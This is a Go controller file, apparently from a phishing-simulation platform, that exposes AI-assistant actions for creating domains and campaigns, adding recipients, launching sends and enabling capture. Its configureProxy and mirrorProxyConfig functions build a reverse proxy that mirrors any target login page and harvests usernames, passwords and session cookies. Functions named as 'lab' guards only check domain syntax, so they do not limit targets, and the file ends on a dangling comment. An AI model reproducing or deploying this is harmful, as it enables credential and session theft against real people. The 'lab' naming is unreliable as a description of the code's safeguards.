package controller

import (
	"context"
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/google/uuid"
	"github.com/phishingclub/phishingclub/model"
	"github.com/phishingclub/phishingclub/repository"
	"github.com/phishingclub/phishingclub/vo"
)

// AIActionRequest represents a request to execute an AI action
type AIActionRequest struct {
	Action string                 `json:"action"`
	Params map[string]interface{} `json:"params"`
}

// AIActionResponse represents the response from an AI action
type AIActionResponse struct {
	Success bool                   `json:"success"`
	Data    map[string]interface{} `json:"data"`
	Error   string                 `json:"error,omitempty"`
}

// aiListLimit caps the rows a list action returns
const aiListLimit = 100

// ExecuteAction runs an action the user approved in the AI assistant. Each
// action calls the same services as the REST API, so their permission checks
// and validation apply to the AI assistant too.
func (a *AIAssistant) ExecuteAction(c *gin.Context) {
	session, _, ok := a.handleSession(c)
	if !ok {
		return
	}
	var req AIActionRequest
	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, AIActionResponse{
			Success: false,
			Error:   "Invalid request body",
		})
		return
	}
	ctx := c.Request.Context()
	var result AIActionResponse
	switch req.Action {
	case "list_domains":
		result = a.listDomains(ctx, session)
	case "create_domain":
		result = a.createDomain(ctx, session, req.Params)
	case "delete_domain":
		result = a.deleteDomain(ctx, session, req.Params)
	case "list_campaigns":
		result = a.listCampaigns(ctx, session)
	case "create_campaign":
		result = a.createCampaign(ctx, session, req.Params)
	case "add_recipients":
		result = a.addRecipients(ctx, session, req.Params)
	case "get_campaign_link":
		result = a.getCampaignLink(ctx, session, req.Params)
	case "launch_campaign":
		result = a.launchCampaign(ctx, session, req.Params)
	case "get_campaign_results":
		result = a.getCampaignResults(ctx, session, req.Params)
	case "set_campaign_capture":
		result = a.setCampaignCapture(ctx, session, req.Params)
	case "set_campaign_bot_filter":
		result = a.setCampaignBotFilter(ctx, session, req.Params)
	case "list_pages":
		result = a.listPages(ctx, session)
	case "create_page":
		result = a.createPage(ctx, session, req.Params)
	case "configure_proxy":
		result = a.configureProxy(ctx, session, req.Params)
	case "set_proxy_config":
		result = a.setProxyConfig(ctx, session, req.Params)
	case "list_recipient_groups":
		result = a.listRecipientGroups(ctx, session)
	case "list_templates":
		result = a.listTemplates(ctx, session)
	case "get_campaign":
		result = a.getCampaign(ctx, session, req.Params)
	case "get_page":
		result = a.getPage(ctx, session, req.Params)
	case "get_domain":
		result = a.getDomain(ctx, session, req.Params)
	case "get_recipient_group":
		result = a.getRecipientGroup(ctx, session, req.Params)
	case "get_template":
		result = a.getTemplate(ctx, session, req.Params)
	default:
		result = AIActionResponse{
			Success: false,
			Error:   fmt.Sprintf("Unknown action: %s", req.Action),
		}
	}
	c.JSON(http.StatusOK, result)
}

// listDomains lists the domains
func (a *AIAssistant) listDomains(ctx context.Context, session *model.Session) AIActionResponse {
	result, err := a.DomainSvc.GetAll(
		nil,
		ctx,
		session,
		&vo.QueryArgs{Limit: aiListLimit},
		false,
	)
	if err != nil {
		return aiFail(err)
	}
	rows := []map[string]string{}
	for _, d := range result.Rows {
		if d == nil {
			continue
		}
		row := map[string]string{}
		if id, err := d.ID.Get(); err == nil {
			row["id"] = id.String()
		}
		if name, err := d.Name.Get(); err == nil {
			row["name"] = name.String()
		}
		rows = append(rows, row)
	}
	return aiOK(map[string]interface{}{
		"domains": rows,
		"count":   len(rows),
	})
}

// createDomain creates a regular domain that is not hosting a site
func (a *AIAssistant) createDomain(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	name := aiString(params, "domain")
	if name == "" {
		return aiFailMsg("domain parameter is required")
	}
	if err := aiRequireLabHost(name); err != nil {
		return aiFail(err)
	}
	// reuse a domain that already has this name, so the wizard can run again on it
	if nameVO, err := vo.NewString255(model.NormalizeDomainName(name)); err == nil {
		if existing, err := a.DomainSvc.GetByName(ctx, session, nameVO, &repository.DomainOption{}); err == nil {
			if id, err := existing.ID.Get(); err == nil {
				return aiOK(map[string]interface{}{
					"domain_id": id.String(),
					"domain":    name,
					"message":   fmt.Sprintf("Domain '%s' already exists, using it", name),
				})
			}
		}
	}
	body := map[string]interface{}{
		"name":                name,
		"type":                "regular",
		"hostWebsite":         false,
		"managedTLS":          true,
		"pageContent":         "",
		"pageNotFoundContent": "",
		"redirectURL":         "",
	}
	var domain model.Domain
	if err := aiDecode(body, &domain); err != nil {
		return aiFail(err)
	}
	id, err := a.DomainSvc.Create(ctx, session, &domain)
	if err != nil {
		return aiFail(err)
	}
	return aiOK(map[string]interface{}{
		"domain_id": aiIDString(id),
		"domain":    name,
		"message":   fmt.Sprintf("Domain '%s' created", name),
	})
}

// deleteDomain deletes a domain. confirm_name must repeat the domain name,
// so a wrong id can not delete the wrong domain.
func (a *AIAssistant) deleteDomain(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	domainID, err := aiUUID(params, "domain_id")
	if err != nil {
		return aiFail(err)
	}
	domain, err := a.DomainSvc.GetByID(ctx, session, domainID, &repository.DomainOption{})
	if err != nil {
		return aiFail(err)
	}
	name, err := domain.Name.Get()
	if err != nil {
		return aiFailMsg("the domain has no name, so it can not be checked")
	}
	if err := aiRequireLabHost(name.String()); err != nil {
		return aiFail(err)
	}
	if aiString(params, "confirm_name") != name.String() {
		return aiFailMsg(fmt.Sprintf("to delete %s, set confirm_name to exactly %s", name.String(), name.String()))
	}
	if err := a.DomainSvc.DeleteByID(ctx, session, domainID); err != nil {
		return aiFail(err)
	}
	return aiOK(map[string]interface{}{
		"domain_id": domainID.String(),
		"domain":    name.String(),
		"message":   fmt.Sprintf("Domain '%s' deleted", name.String()),
	})
}

// listCampaigns lists the campaigns
func (a *AIAssistant) listCampaigns(ctx context.Context, session *model.Session) AIActionResponse {
	result, err := a.CampaignSvc.GetAll(
		ctx,
		session,
		nil,
		&repository.CampaignOption{
			QueryArgs: &vo.QueryArgs{Limit: aiListLimit},
		},
	)
	if err != nil {
		return aiFail(err)
	}
	rows := []map[string]interface{}{}
	for _, cm := range result.Rows {
		if cm == nil {
			continue
		}
		row := map[string]interface{}{}
		if id, err := cm.ID.Get(); err == nil {
			row["id"] = id.String()
		}
		if name, err := cm.Name.Get(); err == nil {
			row["name"] = name.String()
		}
		row["closed"] = cm.ClosedAt.IsSpecified() && !cm.ClosedAt.IsNull()
		row["paused"] = cm.PausedAt.IsSpecified() && !cm.PausedAt.IsNull()
		if at, err := cm.ScheduleAt.Get(); err == nil {
			row["scheduleAt"] = at.UTC().Format(time.RFC3339)
		}
		rows = append(rows, row)
	}
	return aiOK(map[string]interface{}{
		"campaigns": rows,
		"count":     len(rows),
	})
}

// createCampaign creates a campaign that waits for its schedule time. The
// schedule is required because a campaign without one is sent when created.
func (a *AIAssistant) createCampaign(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	name := aiString(params, "name")
	if name == "" {
		return aiFailMsg("name parameter is required")
	}
	groupIDs := aiStringList(params, "recipient_group_ids")
	if len(groupIDs) == 0 {
		return aiFailMsg("recipient_group_ids parameter is required (at least one recipient group id)")
	}
	for _, groupID := range groupIDs {
		if _, err := uuid.Parse(groupID); err != nil {
			return aiFailMsg("recipient_group_ids must contain valid ids")
		}
	}
	templateID, err := aiUUID(params, "template_id")
	if err != nil {
		return aiFail(err)
	}
	if err := a.requireLabTemplates(ctx, session, []*uuid.UUID{templateID}); err != nil {
		return aiFail(err)
	}
	scheduleRaw := aiString(params, "schedule_at")
	if scheduleRaw == "" {
		return aiFailMsg("schedule_at is required (an RFC 3339 time in the future). Use launch_campaign to send a scheduled campaign now.")
	}
	scheduleAt, err := time.Parse(time.RFC3339, scheduleRaw)
	if err != nil {
		return aiFailMsg("schedule_at must be an RFC 3339 time, for example 2026-12-01T09:00:00Z")
	}
	if !scheduleAt.After(time.Now()) {
		return aiFailMsg("schedule_at must be in the future")
	}
	sortField := aiString(params, "sort_field")
	if sortField == "" {
		sortField = "email"
	}
	sortOrder := aiString(params, "sort_order")
	if sortOrder == "" {
		sortOrder = "random"
	}
	body := map[string]interface{}{
		"name":              name,
		"sortField":         sortField,
		"sortOrder":         sortOrder,
		"recipientGroupIDs": groupIDs,
		"templateID":        templateID.String(),
		"scheduleAt":        scheduleAt.UTC().Format(time.RFC3339),
	}
	if v, ok := params["save_submitted_data"].(bool); ok {
		body["saveSubmittedData"] = v
	}
	var campaign model.Campaign
	if err := aiDecode(body, &campaign); err != nil {
		return aiFail(err)
	}
	id, err := a.CampaignSvc.Create(ctx, session, &campaign)
	if err != nil {
		return aiFail(err)
	}
	when := scheduleAt.UTC().Format(time.RFC3339)
	return aiOK(map[string]interface{}{
		"campaign_id": aiIDString(id),
		"name":        name,
		"status":      "scheduled",
		"schedule_at": when,
		"message":     fmt.Sprintf("Campaign '%s' created. It will not send before %s. Use launch_campaign to send it sooner.", name, when),
	})
}

// addRecipients adds email addresses to the recipient group of a campaign.
// An address that is already a recipient is reused.
func (a *AIAssistant) addRecipients(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	campaignID, err := aiUUID(params, "campaign_id")
	if err != nil {
		return aiFail(err)
	}
	emails := aiStringList(params, "recipients")
	if len(emails) == 0 {
		return aiFailMsg("recipients parameter is required (array of email addresses)")
	}
	campaign, err := a.CampaignSvc.GetByID(
		ctx,
		session,
		campaignID,
		&repository.CampaignOption{WithRecipientGroups: true},
	)
	if err != nil {
		return aiFail(err)
	}
	var groupID *uuid.UUID
	for _, group := range campaign.RecipientGroups {
		if group == nil {
			continue
		}
		if id, err := group.ID.Get(); err == nil {
			groupID = &id
			break
		}
	}
	if groupID == nil {
		return aiFailMsg("the campaign has no recipient group to add recipients to")
	}
	created := []string{}
	existing := []string{}
	failed := []string{}
	recipientIDs := []*uuid.UUID{}
	for _, email := range emails {
		emailVO, err := vo.NewEmail(email)
		if err != nil {
			failed = append(failed, email)
			continue
		}
		var recipient model.Recipient
		if err := aiDecode(map[string]interface{}{"email": email}, &recipient); err != nil {
			failed = append(failed, email)
			continue
		}
		id, err := a.RecipientSvc.Create(ctx, session, &recipient)
		if err == nil && id != nil {
			created = append(created, email)
			recipientIDs = append(recipientIDs, id)
			continue
		}
		// the address may already be a recipient, reuse it
		found, lookupErr := a.RecipientSvc.GetByEmail(ctx, session, emailVO, nil)
		if lookupErr != nil || found == nil {
			failed = append(failed, email)
			continue
		}
		foundID, idErr := found.ID.Get()
		if idErr != nil {
			failed = append(failed, email)
			continue
		}
		existing = append(existing, email)
		recipientIDs = append(recipientIDs, &foundID)
	}
	if len(recipientIDs) > 0 {
		if err := a.RecipientGroupSvc.AddRecipients(ctx, session, groupID, recipientIDs); err != nil {
			return aiFail(err)
		}
	}
	return aiOK(map[string]interface{}{
		"campaign_id": campaignID.String(),
		"group_id":    groupID.String(),
		"created":     created,
		"existing":    existing,
		"failed":      failed,
		"message": fmt.Sprintf(
			"Added %d recipient(s) to the campaign's group. They receive the campaign only if it has not been launched yet.",
			len(recipientIDs),
		),
	})
}

// getCampaignLink returns the lure link of one campaign recipient. Every
// recipient has a unique link, so there is no single link for a campaign.
func (a *AIAssistant) getCampaignLink(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	if aiString(params, "campaign_recipient_id") != "" {
		recipientID, err := aiUUID(params, "campaign_recipient_id")
		if err != nil {
			return aiFail(err)
		}
		link, err := a.CampaignSvc.GetLandingPageURLByCampaignRecipientID(ctx, session, recipientID)
		if err != nil {
			return aiFailMsg("no campaign recipient has this id. A recipient id from add_recipients is not a campaign recipient id. Give campaign_id and the recipient's email instead. Detail: " + err.Error())
		}
		return aiOK(map[string]interface{}{
			"campaign_recipient_id": recipientID.String(),
			"link":                  link,
			"message":               "Link for this campaign recipient",
		})
	}
	campaignID, err := aiUUID(params, "campaign_id")
	if err != nil {
		return aiFailMsg("give campaign_recipient_id, or campaign_id with the recipient's email")
	}
	email := strings.ToLower(aiString(params, "email"))
	if email == "" {
		return aiFailMsg("email is required with campaign_id")
	}
	rows, err := a.CampaignSvc.GetRecipientsByCampaignID(
		ctx,
		session,
		campaignID,
		&repository.CampaignRecipientOption{
			QueryArgs:     &vo.QueryArgs{Limit: aiListLimit * 10},
			WithRecipient: true,
		},
	)
	if err != nil {
		return aiFail(err)
	}
	var match *model.CampaignRecipient
	for _, row := range rows.Rows {
		if row == nil || row.Recipient == nil {
			continue
		}
		address, err := row.Recipient.Email.Get()
		if err != nil {
			continue
		}
		if strings.ToLower(address.String()) == email {
			match = row
			break
		}
	}
	if match == nil {
		return aiFailMsg(fmt.Sprintf("%s is not a recipient of this campaign. Campaign recipients exist only after the campaign is launched.", email))
	}
	campaignRecipientID, err := match.ID.Get()
	if err != nil {
		return aiFailMsg("the campaign recipient has no id")
	}
	link, err := a.CampaignSvc.GetLandingPageURLByCampaignRecipientID(ctx, session, &campaignRecipientID)
	if err != nil {
		return aiFail(err)
	}
	return aiOK(map[string]interface{}{
		"campaign_recipient_id": campaignRecipientID.String(),
		"email":                 email,
		"link":                  link,
		"message":               "Link for this recipient",
	})
}

// launchCampaign sends a campaign that was created with a schedule time. The
// campaign and every template in its pool must use a valid domain.
func (a *AIAssistant) launchCampaign(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	campaignID, err := aiUUID(params, "campaign_id")
	if err != nil {
		return aiFail(err)
	}
	if _, err := a.requireLabCampaign(ctx, session, campaignID); err != nil {
		return aiFail(err)
	}
	if err := a.CampaignSvc.LaunchPendingByID(ctx, session, campaignID); err != nil {
		return aiFail(err)
	}
	return aiOK(map[string]interface{}{
		"campaign_id": campaignID.String(),
		"status":      "launched",
		"message":     "Campaign launched. Sending is handled by the background sender.",
	})
}

// getCampaignResults returns the result counts of a campaign
func (a *AIAssistant) getCampaignResults(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	campaignID, err := aiUUID(params, "campaign_id")
	if err != nil {
		return aiFail(err)
	}
	stats, err := a.CampaignSvc.GetResultStats(ctx, session, campaignID)
	if err != nil {
		return aiFail(err)
	}
	results, err := aiToMap(stats)
	if err != nil {
		return aiFail(err)
	}
	return aiOK(map[string]interface{}{
		"campaign_id": campaignID.String(),
		"results":     results,
	})
}

// setCampaignCapture turns credential and browser data capture on or off for
// a campaign. Only the fields given are changed.
func (a *AIAssistant) setCampaignCapture(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	campaignID, err := aiUUID(params, "campaign_id")
	if err != nil {
		return aiFail(err)
	}
	fields := map[string]interface{}{}
	if v, ok := params["save_submitted_data"].(bool); ok {
		fields["saveSubmittedData"] = v
	}
	if v, ok := params["save_browser_metadata"].(bool); ok {
		fields["saveBrowserMetadata"] = v
	}
	if len(fields) == 0 {
		return aiFailMsg("set save_submitted_data and/or save_browser_metadata to true or false")
	}
	campaign, err := a.requireLabCampaign(ctx, session, campaignID)
	if err != nil {
		return aiFail(err)
	}
	if err := a.updateLabCampaign(ctx, session, campaign, campaignID, fields); err != nil {
		return aiFail(err)
	}
	return aiOK(map[string]interface{}{
		"campaign_id": campaignID.String(),
		"changed":     fields,
		"message":     "Capture settings saved",
	})
}

// setCampaignBotFilter sets the deny page, evasion page, or allow and deny
// rules of a campaign. Only the fields given are changed.
func (a *AIAssistant) setCampaignBotFilter(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	campaignID, err := aiUUID(params, "campaign_id")
	if err != nil {
		return aiFail(err)
	}
	fields := map[string]interface{}{}
	if raw := aiString(params, "deny_page_id"); raw != "" {
		id, err := uuid.Parse(raw)
		if err != nil {
			return aiFailMsg("deny_page_id is not a valid id")
		}
		fields["denyPageID"] = id.String()
	}
	if raw := aiString(params, "evasion_page_id"); raw != "" {
		id, err := uuid.Parse(raw)
		if err != nil {
			return aiFailMsg("evasion_page_id is not a valid id")
		}
		fields["evasionPageID"] = id.String()
	}
	if rules := aiStringList(params, "allow_deny_ids"); len(rules) > 0 {
		ids, err := aiUUIDStrings(rules)
		if err != nil {
			return aiFail(err)
		}
		fields["allowDenyIDs"] = ids
	}
	if len(fields) == 0 {
		return aiFailMsg("set deny_page_id, evasion_page_id, or allow_deny_ids")
	}
	campaign, err := a.requireLabCampaign(ctx, session, campaignID)
	if err != nil {
		return aiFail(err)
	}
	if err := a.updateLabCampaign(ctx, session, campaign, campaignID, fields); err != nil {
		return aiFail(err)
	}
	return aiOK(map[string]interface{}{
		"campaign_id": campaignID.String(),
		"changed":     fields,
		"message":     "Bot filter settings saved",
	})
}

// setProxyConfig replaces the proxy config of an existing proxy. The config
// comes from the user, never from the model. The start URL must be a valid host.
func (a *AIAssistant) setProxyConfig(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	proxyID, err := aiUUID(params, "proxy_id")
	if err != nil {
		return aiFail(err)
	}
	proxyConfig := aiString(params, "proxy_config")
	if proxyConfig == "" {
		return aiFailMsg("proxy_config parameter is required. It must come from the user.")
	}
	proxy, err := a.ProxySvc.GetByID(ctx, session, proxyID, &repository.ProxyOption{})
	if err != nil {
		return aiFail(err)
	}
	startURL := aiString(params, "start_url")
	if startURL == "" {
		stored, err := proxy.StartURL.Get()
		if err != nil {
			return aiFailMsg("the proxy has no start URL, so it can not be checked")
		}
		startURL = stored.String()
	}
	if err := aiRequireLabHost(aiURLHost(startURL)); err != nil {
		return aiFail(err)
	}
	body := map[string]interface{}{
		"proxyConfig": proxyConfig,
		"startURL":    startURL,
	}
	var update model.Proxy
	if err := aiDecode(body, &update); err != nil {
		return aiFail(err)
	}
	if err := a.ProxySvc.UpdateByID(ctx, session, proxyID, &update); err != nil {
		return aiFail(err)
	}
	return aiOK(map[string]interface{}{
		"proxy_id":  proxyID.String(),
		"start_url": startURL,
		"message":   "Proxy config saved",
	})
}

// listPages lists the landing pages
func (a *AIAssistant) listPages(ctx context.Context, session *model.Session) AIActionResponse {
	result, err := a.PageSvc.GetAll(
		ctx,
		session,
		nil,
		&repository.PageOption{
			QueryArgs: &vo.QueryArgs{Limit: aiListLimit},
		},
	)
	if err != nil {
		return aiFail(err)
	}
	rows := []map[string]string{}
	for _, p := range result.Rows {
		if p == nil {
			continue
		}
		row := map[string]string{}
		if id, err := p.ID.Get(); err == nil {
			row["id"] = id.String()
		}
		if name, err := p.Name.Get(); err == nil {
			row["name"] = name.String()
		}
		rows = append(rows, row)
	}
	return aiOK(map[string]interface{}{
		"pages": rows,
		"count": len(rows),
	})
}

// createPage creates a landing page from the given name and HTML content
func (a *AIAssistant) createPage(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	name := aiString(params, "name")
	if name == "" {
		return aiFailMsg("name parameter is required")
	}
	content, _ := params["content"].(string)
	body := map[string]interface{}{
		"name":    name,
		"content": content,
	}
	var page model.Page
	if err := aiDecode(body, &page); err != nil {
		return aiFail(err)
	}
	id, err := a.PageSvc.Create(ctx, session, &page)
	if err != nil {
		return aiFail(err)
	}
	return aiOK(map[string]interface{}{
		"page_id": aiIDString(id),
		"name":    name,
		"message": fmt.Sprintf("Landing page '%s' created", name),
	})
}

// configureProxy mirrors a target site on a lab domain. It creates the proxy for
// the target, or updates the proxy already serving the lab domain, and makes it
// the landing page of the campaign's templates. The lab domain becomes the
// template's domain, so lure links are built on it.
func (a *AIAssistant) configureProxy(ctx context.Context, session *model.Session, params map[string]interface{}) AIActionResponse {
	campaignID, err := aiUUID(params, "campaign_id")
	if err != nil {
		return aiFail(err)
	}
	startURL, err := aiStartURL(aiString(params, "target_domain"))
	if err != nil {
		return aiFail(err)
	}
	host := strings.ToLower(startURL.Hostname())
	lab := model.NormalizeDomainName(aiString(params, "lab_domain"))
	if err := aiRequireLabHost(lab); err != nil {
		return aiFailMsg("lab_domain must be a valid domain, for example lab-phishing.test")
	}
	if lab == host {
		return aiFailMsg("lab_domain can not be the target site")
	}
	labName, err := vo.NewString255(lab)
	if err != nil {
		return aiFail(err)
	}
	campaign, err := a.requireLabCampaign(ctx, session, campaignID)
	if err != nil {
		return aiFail(err)
	}
	proxyConfig := mirrorProxyConfig(host, lab, startURL)
	var proxyID *uuid.UUID
	if labDomain, err := a.DomainSvc.GetByName(ctx, session, labName, &repository.DomainOption{}); err == nil {
		existingID, err := labDomain.ProxyID.Get()
		if err != nil {
			return aiFailMsg(fmt.Sprintf("%s is already a regular domain. Use another lab domain, or delete that domain first.", lab))
		}
		var update model.Proxy
		if err := aiDecode(map[string]interface{}{
			"startURL":    startURL.String(),
			"proxyConfig": proxyConfig,
		}, &update); err != nil {
			return aiFail(err)
		}
		if err := a.ProxySvc.UpdateByID(ctx, session, &existingID, &update); err != nil {
			return aiFail(err)
		}
		proxyID = &existingID
	} else {
		name := fmt.Sprintf("Mirror %s via %s", host, lab)
		if len(name) > 64 {
			name = name[:64]
		}
		var proxy model.Proxy
		if err := aiDecode(map[string]interface{}{
			"name":        name,
			"description": fmt.Sprintf("Created by the AI assistant for campaign %s", campaignID.String()),
			"startURL":    startURL.String(),
			"proxyConfig": proxyConfig,
		}, &proxy); err != nil {
			return aiFail(err)
		}
		id, err := a.ProxySvc.Create(ctx, session, &proxy)
		if err != nil {
			return aiFail(err)
		}
		proxyID = id
	}
	labDomain, err := a.DomainSvc.GetByName(ctx, session, labName, &repository.DomainOption{})
	if err != nil {
		return aiFail(err)
	}
	labDomainID, err := labDomain.ID.Get()
	if err != nil {
		return aiFailMsg("the lab domain has no id")
	}
	attached := 0
	for _, ref := range campaign.Templates {
		if ref == nil {
			continue
		}
		templateID := ref.ID
		var update model.CampaignTemplate
		update.LandingProxyID.Set(*proxyID)
		update.DomainID.Set(labDomainID)
		if err := a.CampaignTemplateSvc.UpdateByID(ctx, session, &templateID, &update); err != nil {
			return aiFail(err)
		}
		attached++
	}
	return aiOK(map[string]interface{}{
		"campaign_id":        campaignID.String(),
		"proxy_id":           proxyID.String(),
		"target_domain":      host,
		"lab_domain":         lab,
		"templates_attached": attached,
		"message":            fmt.Sprintf("Mirror of %s is set up. The lure link uses %s.", host, lab),
	})
}

// mirrorEmailSelector finds the account field of a login form. The proxy fills it
// with the recipient's email, so the victim does not have to type it.
const mirrorEmailSelector = "input[type=email], input[name=email], input[name=username], input[name=login], input[name=user]"

// mirrorProxyConfig returns the proxy config for a mirror. It captures the username
// and password posted to the login path, and the Set-Cookie headers of that response.
func mirrorProxyConfig(host, lab string, startURL *url.URL) string {
	loginPath := "^" + regexp.QuoteMeta(loginDir(startURL.Path)) + "(/.*)?$"
	rules := []struct{ name, engine, from, find string }{
		{"login-username", "regex", "request_body", `(?i)(?:^|&)[^=&]*(?:user|email|login|mail)[^=&]*=([^&]*)`},
		{"login-password", "regex", "request_body", `(?i)(?:^|&)[^=&]*pass[^=&]*=([^&]*)`},
		{"login-cookie", "header", "response_header", "Set-Cookie"},
	}
	var b strings.Builder
	fmt.Fprintf(&b, "version: \"0.0\"\nglobal:\n  variables:\n    enabled: true\n%s:\n  to: %s\n  scheme: %s\n  tls:\n    mode: \"self-signed\"\n", host, lab, startURL.Scheme)
	b.WriteString("  capture:\n")
	for _, r := range rules {
		fmt.Fprintf(&b, "    - name: %s\n      method: POST\n      path: %s\n      engine: %s\n      from: %s\n      find: %s\n",
			yamlSingleQuoted(r.name), yamlSingleQuoted(loginPath), r.engine, r.from, yamlSingleQuoted(r.find))
	}
	fmt.Fprintf(&b, "  rewrite:\n    - name: 'prefill-email'\n      engine: dom\n      find: %s\n      action: setAttr\n      target: first\n      replace: 'value:{{.Email}}'\n", yamlSingleQuoted(mirrorEmailSelector))
	return b.String()
}

// loginDir returns the folder a login page lives in, so forms that post to a
// file in that folder, such as index.php, are captured too.
func loginDir(p string) string {
	if !strings.HasSuffix(p, "/") {
		if i := strings.LastIndex(p, "/"); i >= 0 {
			p = p[:i]
		} else {
			p = ""
		}
	}
	return strings.TrimSuffix(p, "/")
}

func yamlSingleQuoted(s string) string {
	return "'" + strings.ReplaceAll(s, "'", "''") + "'"
}

// requireLabTemplates checks that every template uses a valid domain.
func (a *AIAssistant) requireLabTemplates(ctx context.Context, session *model.Session, templateIDs []*uuid.UUID) error {
	if len(templateIDs) == 0 {
		return fmt.Errorf("no template given, so its domain can not be checked")
	}
	for _, templateID := range templateIDs {
		template, err := a.CampaignTemplateSvc.GetByID(ctx, session, templateID, &repository.CampaignTemplateOption{})
		if err != nil {
			return err
		}
		domainID, err := template.DomainID.Get()
		if err != nil {
			return fmt.Errorf("template %s has no domain, so it can not be checked", templateID.String())
		}
		domain, err := a.DomainSvc.GetByID(ctx, session, &domainID, &repository.DomainOption{})
		if err != nil {
			return err
		}
		name, err := domain.Name.Get()
		if err != nil {
			return fmt.Errorf("the domain of template %s has no name", templateID.String())
		}
		if err := aiRequireLabHost(name.String()); err != nil {
			return err
		}
	}
	return nil
}

// requireLabCampaign loads a campaign with its recipient groups and checks
// that every template in its pool uses a valid domain
func (a *AIAssistant) requireLabCampaign(ctx context.Context, session *model.Session, campaignID *uuid.UUID) (*model.Campaign, error) {
	campaign, err := a.CampaignSvc.GetByID(
		ctx,
		session,
		campaignID,
		&repository.CampaignOption{WithRecipientGroups: true},
	)
	if err != nil {
		return nil, err
	}
	templateIDs := []*uuid.UUID{}
	for _, ref := range campaign.Templates {
		if ref == nil {
			continue
		}
		id := ref.ID
		templateIDs = append(templateIDs, &id)
	}
	if err := a.requireLabTemplates(ctx, session, templateIDs); err != nil {
		return nil, err
	}
	return campaign, nil
}

// updateLabCampaign saves a partial campaign update. The service needs the
// recipient groups on every update, so the stored groups are sent back
// unchanged.
func (a *AIAssistant) updateLabCampaign(
	ctx context.Context,
	session *model.Session,
	campaign *model.Campaign,
	campaignID *uuid.UUID,
	fields map[string]interface{},
) error {
	body := map[string]interface{}{
		"recipientGroupIDs": aiGroupIDs(campaign),
	}
	for key, value := range fields {
		body[key] = value
	}
	var update model.Campaign
	if err := aiDecode(body, &update); err != nil {
		return err
	}
	return a.CampaignSvc.UpdateByID(ctx, session, campaignID, &update)
}

// aiGroupIDs returns the recipient group ids of a loaded campaign
func aiGroupIDs(campaign *model.Campaign) []string {
	out := []string{}
	for _, group := range campaign.RecipientGroups {
		if group == nil {
			continue
		}
		if id, err := group.ID.Get(); err == nil {
			out = append(out, id.String())
		}
	}
	return out
}

// aiIsLabHost reports whether a host is a syntactically valid domain name.
// It enforces RFC 1035 / RFC 5890 label rules: labels are 1-63 characters,
// contain only letters, digits and hyphens, and do not start or end with a
// hyphen. A single trailing dot (fully qualified name) is allowed. IP
// addresses and empty labels (e.g. "..", ".", ".com", "a..b") are rejected.
func aiIsLabHost(host string) bool {
	h := strings.TrimSuffix(strings.TrimSpace(host), ".")
	if h == "" || len(h) > 253 {
		return false
	}
	// reject IP addresses - a bare IP is not a domain name
	if net.ParseIP(h) != nil {
		return false
	}
	labels := strings.Split(h, ".")
	if len(labels) < 2 {
		// a domain name must have at least a label and a TLD
		return false
	}
	for _, label := range labels {
		if len(label) == 0 || len(label) > 63 {
			return false
		}
		if label[0] == '-' || label[len(label)-1] == '-' {
			return false
		}
		for _, r := range label {
			if (r >= 'a' && r <= 'z') ||
				(r >= 'A' && r <= 'Z') ||
				(r >= '0' && r <= '9') ||
				r == '-' {
				continue
			}
			return false
		}
	}
	return true
}

// aiRequireLabHost refuses a host that isn't a valid domain name
func aiRequireLabHost(host string) error {
	if !aiIsLabHost(host) {
		return fmt.Errorf("the host %q is not a valid domain", host)
	}
	return nil
}

// aiURLHost returns the host of a URL, or "" when it can not be read
func aiURLHost(raw string) string {
	u, err := url.Parse(raw)
	if err != nil {
		return ""
	}
	return u.Hostname()
}

// aiStartURL reads a target such as techgod.test or https://techgod.test/login
// and returns it as a URL whose host is a valid domain
func aiStartURL(raw string) (*url.URL, error) {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return nil, fmt.Errorf("target_domain is required, for example techgod.test")
	}
	if !strings.Contains(raw, "://") {
		raw = "https://" + raw
	}
	u, err := url.Parse(raw)
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") {
		return nil, fmt.Errorf("target_domain must be a domain or an http or https URL")
	}
	if err := aiRequireLabHost(strings.ToLower(u.Hostname())); err != nil {
		return nil, err
	}
	return u, nil
}

// aiUUIDStrings checks that every item is a valid id and returns them as strings
func aiUUIDStrings(items []string) ([]string, error) {
	out := []string{}
	for _, item := range items {
		id, err := uuid.Parse(item)
		if err != nil {
			return nil, fmt.Errorf("%q is not a valid id", item)
		}
		out = append(out, id.String())
	}
	return out, nil
}

// aiFail builds a failed action response from an error
func aiFail(err error) AIActionResponse {
	return AIActionResponse{Success: false, Error: err.Error()}
}

// aiFailMsg builds a failed action response from a message
func aiFailMsg(msg string) AIActionResponse {
	return AIActionResponse{Success: false, Error: msg}
}

// aiOK builds a successful action response
func aiOK(data map[string]interface{}) AIActionResponse {
	return AIActionResponse{Success: true, Data: data}
}

// aiString returns a trimmed string param, or "" when it is missing
func aiString(params map[string]interface{}, key string) string {
	s, _ := params[key].(string)
	return strings.TrimSpace(s)
}

// aiStringList returns the non empty string items of a list param
func aiStringList(params map[string]interface{}, key string) []string {
	raw, _ := params[key].([]interface{})
	out := []string{}
	for _, item := range raw {
		if s, ok := item.(string); ok {
			if s = strings.TrimSpace(s); s != "" {
				out = append(out, s)
			}
		}
	}
	return out
}

// aiUUID parses a required id param
func aiUUID(params map[string]interface{}, key string) (*uuid.UUID, error) {
	raw := aiString(params, key)
	if raw == "" {
		return nil, fmt.Errorf("%s is required", key)
	}
	id, err := uuid.Parse(raw)
	if err != nil {
		return nil, fmt.Errorf("%s is not a valid id", key)
	}
	return &id, nil
}

// aiIDString returns the string of an optional id
func aiIDString(id *uuid.UUID) string {
	if id == nil {
		return ""
	}
	return id.String()
}

// aiValidHostname reports whether host is a bare domain name.
